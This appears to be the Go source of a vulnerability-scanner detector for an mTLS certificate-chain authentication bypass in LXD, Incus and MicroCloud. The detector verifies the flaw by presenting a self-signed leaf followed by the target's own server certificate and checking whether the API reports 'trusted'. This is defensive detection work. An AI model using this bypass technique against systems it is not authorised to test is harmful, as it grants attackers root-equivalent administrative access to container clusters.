/*
 * Copyright 2026 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 * http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

// Package lxdmtlsbypass provides a detector for CVE-2026-112816 (GHSA-xg75-xf37-cph9)
// mTLS certificate chain validation bypass in Canonical LXD, Incus, and MicroCloud.
package lxdmtlsbypass

import (
	"context"
	"crypto"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"math/big"
	"net"
	"net/http"
	"net/url"
	"regexp"
	"sync"
	"time"

	"github.com/google/goonami-scanner/core/config"
	"github.com/google/goonami-scanner/core/log"
	"github.com/google/goonami-scanner/core/module"
	goohttp "github.com/google/goonami-scanner/core/net/http"
	"github.com/google/goonami-scanner/core/net/netservice"
	"github.com/google/goonami-scanner/core/report/finding"
)

const (
	moduleName         = "dt/lxdmtlsbypass"
	defaultTimeout     = 5 * time.Second
	maxResponseBodyLen = 64 * 1024
)

// ErrConfigNil is returned when New is called with a nil config.
var ErrConfigNil = errors.New("config is nil")

type tlsDialFunc func(reqCtx, dialCtx context.Context, network, addr string, tlsCfg *tls.Config) (net.Conn, tls.ConnectionState, error)

func init() {
	module.RegisterDetector(moduleName, New)
}

// Module implements the module.VulnDetector interface for CVE-2026-112816 in
// Canonical LXD, Incus, and MicroCloud.
type Module struct {
	*module.BaseModule
	timeout              time.Duration
	maxResponseBodyBytes int
	forbiddenPaths       []*regexp.Regexp
	dialTLS              tlsDialFunc
}

// New returns a new Module instance configured from cfg.
func New(ctx context.Context, cfg *config.Config) (module.VulnDetector, error) {
	if cfg == nil {
		return nil, ErrConfigNil
	}

	forbiddenPaths, err := goohttp.ForbiddenPaths(cfg)
	if err != nil {
		return nil, err
	}

	timeout := cfg.HTTPTimeoutPerRequest()
	if timeout <= 0 {
		timeout = defaultTimeout
	}

	maxBodyBytes := maxResponseBodyLen
	if cfgMax := cfg.MaxHTTPResponseBodySizeBytes(); cfgMax > 0 && cfgMax < maxBodyBytes {
		maxBodyBytes = cfgMax
	}

	return &Module{
		BaseModule:           module.NewBaseModule(moduleName),
		timeout:              timeout,
		maxResponseBodyBytes: maxBodyBytes,
		forbiddenPaths:       forbiddenPaths,
		dialTLS:              defaultDialTLS,
	}, nil
}

// Advisories returns the base vulnerability metadata reported by this module.
func (m *Module) Advisories() []*finding.Vulnerability {
	return []*finding.Vulnerability{baseVulnerability()}
}

func baseVulnerability() *finding.Vulnerability {
	return finding.NewVulnerability(finding.VulnerabilityOptions{
		MainID: finding.ID{
			Publisher: "GOOGLE",
			Value:     "LXD_INCUS_MTLS_CERT_CHAIN_AUTH_BYPASS",
		},
		RelatedIDs: []finding.ID{
			{
				Publisher: "CVE",
				Value:     "CVE-2026-112816",
			},
		},
		Severity: finding.SeverityCritical,
		Title:    "Canonical LXD, Incus & MicroCloud mTLS Certificate Chain Validation Bypass (CVE-2026-112816)",
		Description: "Canonical LXD (<= 4.0.14, <= 5.0.10, <= 5.21.8, <= 6.10.0), Linux Containers Incus (< 7.6.0), " +
			"and Canonical MicroCloud (< 2.1.5, < 3.4.1) iterate over every certificate in the client's " +
			"presented TLS certificate chain (r.TLS.PeerCertificates) inside (*Daemon).Authenticate and " +
			"check each certificate against the daemon's trust store and server certificate via " +
			"util.CheckTrustState. Because Go's crypto/tls with tls.RequestClientCert only verifies " +
			"private-key possession (CertificateVerify) for the leaf certificate (PeerCertificates[0]), " +
			"an unauthenticated remote attacker can present an ephemeral self-signed leaf certificate " +
			"followed by the target daemon's own public TLS server certificate (PeerCertificates[1]) to " +
			"bypass mTLS authentication and obtain full root-equivalent cluster administrative access.",
		Recommendation: "Upgrade Canonical LXD to >= 4.0.15, >= 5.0.11, >= 5.21.9, or >= 6.10.1, Linux Containers " +
			"Incus to >= 7.6.0, or Canonical MicroCloud to >= 2.1.5 or >= 3.4.1 so that client " +
			"certificate trust verification evaluates strictly the leaf certificate " +
			"(r.TLS.PeerCertificates[0]), and restrict exposure of the LXD/Incus HTTPS listener (TCP port " +
			"8443) to trusted management networks.",
	})
}

// Detect checks whether the target network service is vulnerable to CVE-2026-112816.
func (m *Module) Detect(ctx context.Context, service *netservice.NetworkService) error {
	ctx = log.ContextForModuleAndService(ctx, m.Name(), service) // NOMUTANTS -- attaches diagnostic log metadata to context without altering detection output.
	if err := ctx.Err(); err != nil {
		return err
	}
	if !service.IsTCP() || !service.HasTLS() {
		return nil
	}

	addr, err := service.URIAuthority()
	if err != nil {
		return err
	}

	vulnerable, err := m.isServiceVulnerable(ctx, addr)
	if err != nil {
		return err
	}
	if !vulnerable {
		return nil
	}

	service.AddVulnerability(ctx, buildVulnerability(addr), finding.VulnTypeVerified)
	return nil
}

type lxdAPIResponse struct {
	Type       string         `json:"type"`
	Status     string         `json:"status"`
	StatusCode int            `json:"status_code"`
	Metadata   lxdAPIMetadata `json:"metadata"`
}

type lxdAPIMetadata struct {
	APIVersion string `json:"api_version"`
	Auth       string `json:"auth"`
}

func (m *Module) isServiceVulnerable(ctx context.Context, addr string) (bool, error) {
	leafDER, leafKey, err := generateEphemeralLeafCert()
	if err != nil {
		return false, err
	}

	// Probe 1 (Negative Control & Server Certificate Harvest):
	// Present only the ephemeral self-signed leaf certificate. The target must
	// respond as an LXD/Incus /1.0 endpoint with "auth": "untrusted" and provide
	// its own X.509 server certificate during the TLS handshake.
	probe1Resp, serverCertDER, err := m.sendAPIProbe(ctx, addr, [][]byte{leafDER}, leafKey)
	if err != nil {
		if ctxErr := ctx.Err(); ctxErr != nil {
			return false, ctxErr
		}
		log.DebugContextf(ctx, log.DebugLevelService, "Probe 1 to %s did not match LXD/Incus TLS endpoint: %v", addr, err) // NOMUTANTS -- diagnostic debug logging only.
		return false, nil
	}
	if probe1Resp.Metadata.Auth != "untrusted" {
		return false, nil
	}

	// Probe 2 (Differential Chain Probe):
	// Open a fresh TLS connection presenting [leafDER, serverCertDER] signed only
	// with leafKey. Vulnerable LXD/Incus/MicroCloud daemons iterate over all
	// r.TLS.PeerCertificates in (*Daemon).Authenticate and trust PeerCertificates[1]
	// because it matches d.endpoints.NetworkCert() / the server trust store.
	probe2Resp, _, err := m.sendAPIProbe(ctx, addr, [][]byte{leafDER, serverCertDER}, leafKey)
	if err != nil {
		if ctxErr := ctx.Err(); ctxErr != nil {
			return false, ctxErr
		}
		log.DebugContextf(ctx, log.DebugLevelService, "Probe 2 to %s failed: %v", addr, err) // NOMUTANTS -- diagnostic debug logging only.
		return false, nil
	}
	return probe2Resp.Metadata.Auth == "trusted", nil
}

func isValidLXDResponse(resp *lxdAPIResponse) bool {
	return resp != nil &&
		resp.Type == "sync" &&
		resp.StatusCode == http.StatusOK &&
		resp.Metadata.APIVersion == "1.0"
}

type cancelableConn struct {
	net.Conn
	stopOnce sync.Once
	stop     func() bool
	done     <-chan struct{}
}

func (c *cancelableConn) Close() error {
	c.stopOnce.Do(func() {
		if !c.stop() { // NOMUTANTS -- wait for in-flight AfterFunc goroutine before closing conn.
			<-c.done // NOMUTANTS -- wait for in-flight AfterFunc goroutine before closing conn.
		}
	})
	return c.Conn.Close()
}

func defaultDialTLS(reqCtx, dialCtx context.Context, network, addr string, tlsCfg *tls.Config) (net.Conn, tls.ConnectionState, error) {
	var dialer net.Dialer
	rawConn, err := dialer.DialContext(dialCtx, network, addr)
	if err != nil {
		return nil, tls.ConnectionState{}, err
	}

	afterDone := make(chan struct{})
	stop := context.AfterFunc(reqCtx, func() {
		defer close(afterDone)
		// Expire the socket strictly after reqCtx (and any parent ctx) transitions
		// to done so callers checking ctx.Err() never observe an i/o timeout ahead
		// of ctx's cancellation timer.
		_ = rawConn.SetDeadline(time.Unix(1, 0))
	})

	tlsConn := tls.Client(rawConn, tlsCfg)
	cc := &cancelableConn{
		Conn: tlsConn,
		stop: stop,
		done: afterDone,
	}
	if err := tlsConn.HandshakeContext(dialCtx); err != nil {
		_ = cc.Close() // NOMUTANTS -- socket cleanup on TLS handshake error.
		return nil, tls.ConnectionState{}, err
	}
	return cc, tlsConn.ConnectionState(), nil
}

func extractLeafCertDER(state tls.ConnectionState) ([]byte, error) {
	if len(state.PeerCertificates) == 0 || state.PeerCertificates[0] == nil || len(state.PeerCertificates[0].Raw) == 0 {
		return nil, errors.New("server presented no TLS certificates")
	}
	return append([]byte(nil), state.PeerCertificates[0].Raw...), nil
}

func (m *Module) sendAPIProbe(ctx context.Context, addr string, clientCertChain [][]byte, clientKey crypto.PrivateKey) (*lxdAPIResponse, []byte, error) {
	probeURL := &url.URL{
		Scheme: "https",
		Host:   addr,
		Path:   "/1.0",
	}
	if goohttp.IsURLPathForbidden(probeURL, m.forbiddenPaths) {
		return nil, nil, fmt.Errorf("%w: %s", goohttp.ErrForbiddenPath, probeURL.Path)
	}

	reqCtx, cancel := context.WithTimeout(ctx, m.timeout) // NOMUTANTS -- defensive per-probe timeout bound.
	defer cancel()                                        // NOMUTANTS -- context resource cleanup.

	var harvestedServerCertDER []byte
	clientCert := &tls.Certificate{
		Certificate: clientCertChain,
		PrivateKey:  clientKey,
	}

	tlsCfg := &tls.Config{
		// Scanner probes arbitrary network endpoints that frequently serve self-signed or IP-bound certificates.
		InsecureSkipVerify: true, // NOLINT
		GetClientCertificate: func(*tls.CertificateRequestInfo) (*tls.Certificate, error) {
			return clientCert, nil
		},
	}

	// A scoped http.Transport with DisableKeepAlives and ResponseHeaderTimeout is required
	// instead of goohttp.SharedClient because each probe must perform a fresh TLS handshake
	// with a per-probe GetClientCertificate chain and harvest the peer's server certificate.
	tr := &http.Transport{
		DisableKeepAlives:     true,      // NOMUTANTS -- ensures each probe opens a fresh TLS handshake.
		ResponseHeaderTimeout: m.timeout, // NOMUTANTS -- defensive response header timeout bound.
		DialTLSContext: func(dialCtx context.Context, network, dialAddr string) (net.Conn, error) {
			conn, state, err := m.dialTLS(reqCtx, dialCtx, network, dialAddr, tlsCfg)
			if err != nil {
				return nil, err
			}
			certDER, err := extractLeafCertDER(state)
			if err != nil {
				_ = conn.Close() // NOMUTANTS -- socket cleanup when server presents no TLS certificate.
				return nil, err
			}
			harvestedServerCertDER = certDER
			return conn, nil
		},
	}
	defer tr.CloseIdleConnections() // NOMUTANTS -- transport connection cleanup.

	req, err := http.NewRequestWithContext(reqCtx, http.MethodGet, probeURL.String(), nil)
	if err != nil {
		return nil, nil, err
	}
	req.Header.Set("Accept", "application/json")
	req.Header.Set("User-Agent", "TsunamiSecurityScanner")

	client := &http.Client{
		Transport: tr,
		// Refuse HTTP redirects so 3xx responses never trigger off-target SSRF or replay probes.
		CheckRedirect: func(*http.Request, []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	httpResp, err := client.Do(req)
	if err != nil {
		return nil, nil, err
	}
	defer httpResp.Body.Close() // NOMUTANTS -- response body cleanup.

	if httpResp.StatusCode != http.StatusOK {
		return nil, nil, fmt.Errorf("unexpected HTTP status %d", httpResp.StatusCode)
	}

	body, err := goohttp.ReadBody(httpResp, m.maxResponseBodyBytes)
	if err != nil {
		return nil, nil, err
	}

	var parsed lxdAPIResponse
	if err := json.Unmarshal(body, &parsed); err != nil {
		return nil, nil, err
	}
	if !isValidLXDResponse(&parsed) {
		return nil, nil, fmt.Errorf("unexpected LXD API response metadata")
	}
	return &parsed, harvestedServerCertDER, nil
}

func generateEphemeralLeafCert() ([]byte, crypto.Signer, error) {
	var rawScalar [32]byte
	if _, err := io.ReadFull(rand.Reader, rawScalar[:]); err != nil {
		return nil, nil, err
	}
	// Ensure 1 <= scalar < P-256 curve order.
	rawScalar[0] = (rawScalar[0] & 0x7f) | 0x01 // NOMUTANTS -- clamps random scalar into valid P-256 curve order range.

	// SEC 1 ECPrivateKey ASN.1 DER envelope for prime256v1 (OID 1.2.840.10045.3.1.7).
	sec1DER := make([]byte, 0, 51)
	sec1DER = append(sec1DER, 0x30, 0x31, 0x02, 0x01, 0x01, 0x04, 0x20)
	sec1DER = append(sec1DER, rawScalar[:]...)
	sec1DER = append(sec1DER, 0xa0, 0x0a, 0x06, 0x08, 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x03, 0x01, 0x07)

	privKey, err := x509.ParseECPrivateKey(sec1DER)
	if err != nil {
		return nil, nil, err
	}
	now := time.Now()
	tmpl := &x509.Certificate{
		SerialNumber: big.NewInt(1),
		Subject: pkix.Name{
			CommonName: "tsunami-ephemeral-probe",
		},
		NotBefore:             now.Add(-5 * time.Minute),
		NotAfter:              now.Add(1 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageClientAuth},
		BasicConstraintsValid: true,
	}
	certDER, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, privKey.Public(), privKey)
	if err != nil {
		return nil, nil, err
	}
	return certDER, privKey, nil
}

func buildVulnerability(addr string) *finding.Vulnerability {
	vuln := baseVulnerability()
	vuln.AddTextDetail(
		"Paired differential mTLS certificate chain bypass verified on GET /1.0",
		fmt.Sprintf("Target https://%s/1.0 returned \"auth\":\"untrusted\" for a single self-signed leaf certificate and transitioned to \"auth\":\"trusted\" when the server's own TLS certificate was appended as PeerCertificates[1].", addr),
	)
	return vuln
}
